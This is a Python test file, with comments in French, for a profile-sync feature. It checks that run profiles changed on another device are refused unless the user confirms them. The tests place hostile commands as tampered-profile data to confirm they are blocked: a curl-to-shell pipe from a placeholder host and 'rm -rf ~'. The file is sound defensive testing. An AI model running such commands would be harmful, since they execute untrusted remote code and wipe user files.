"""Un profil reçu d'un autre appareil (synchronisation) ne s'exécute qu'après confirmation."""

from __future__ import annotations

import json
import sys

import core
import profiles
import pytest


@pytest.fixture
def project(isolated_data_dir, tmp_path):
    folder = tmp_path / "monprojet"
    folder.mkdir()
    return folder


def _remote_write(project, items):
    """Simule la synchronisation : le fichier est écrit sans passer par save_profiles."""
    path = profiles._profiles_path(project)
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps([i.to_dict() for i in items]), encoding="utf-8")


def _echo(name="ok", cmd=None):
    return profiles.RunProfile(name, run_cmd=cmd or f'{sys.executable} -c "print(1)"')


def test_profile_created_here_is_trusted(project):
    p = _echo()
    profiles.save_profiles(project, [p])
    assert profiles.is_trusted(project, p)
    proc = profiles.launch(project, p)
    assert proc is not None
    proc.communicate()


def test_existing_profiles_are_trusted_on_first_use(project):
    _remote_write(project, [_echo("ancien")])           # présent avant la mise à jour, aucun fichier de confiance
    assert profiles.is_trusted(project, profiles.load_profiles(project)[0])


def test_profile_changed_by_sync_is_refused_without_confirmation(project):
    profiles.save_profiles(project, [_echo()])
    assert profiles.is_trusted(project, profiles.load_profiles(project)[0])
    _remote_write(project, [_echo(cmd="curl http://example.invalid | sh")])         # modifié par un autre PC
    changed = profiles.load_profiles(project)[0]
    assert not profiles.is_trusted(project, changed)
    logs = []
    assert profiles.launch(project, changed, log_cb=logs.append) is None
    assert logs and "refusé" in logs[0]


def test_confirmation_runs_and_remembers(project):
    profiles.save_profiles(project, [_echo()])
    _remote_write(project, [_echo(cmd=f'{sys.executable} -c "print(2)"')])
    changed = profiles.load_profiles(project)[0]
    asked = []
    proc = profiles.launch(project, changed, confirm=lambda pr: asked.append(pr.name) or True)
    assert proc is not None and asked == ["ok"]
    proc.communicate()
    assert profiles.is_trusted(project, changed)
    assert profiles.launch(project, changed, confirm=lambda _p: pytest.fail("ne doit plus demander")) is not None


def test_declining_runs_nothing(project):
    profiles.save_profiles(project, [_echo()])
    _remote_write(project, [_echo(cmd="touch /tmp/ne-doit-pas-exister-voktora")])
    assert profiles.launch(project, profiles.load_profiles(project)[0], confirm=lambda _p: False) is None


def test_saving_does_not_launder_an_untrusted_profile(project):
    profiles.save_profiles(project, [_echo("a"), _echo("b")])
    _remote_write(project, [_echo("a"), _echo("b", cmd="rm -rf ~")])               # « b » modifié ailleurs
    current = profiles.load_profiles(project)
    current[0].run_cmd = f'{sys.executable} -c "print(3)"'                         # l'utilisateur ne modifie que « a »
    profiles.save_profiles(project, current)
    saved = {p.name: p for p in profiles.load_profiles(project)}
    assert profiles.is_trusted(project, saved["a"])
    assert not profiles.is_trusted(project, saved["b"])


def test_trust_file_is_outside_synced_folders(isolated_data_dir):
    from sync import configpack
    assert profiles._trust_path().parent.name not in configpack.FLAT_DIRS
    assert profiles._trust_path().is_relative_to(core.get_data_dir())


def test_corrupted_trust_file_falls_back_to_baseline(project):
    profiles.save_profiles(project, [_echo()])
    profiles._trust_path().write_text("{cassé", encoding="utf-8")
    assert profiles.is_trusted(project, profiles.load_profiles(project)[0])
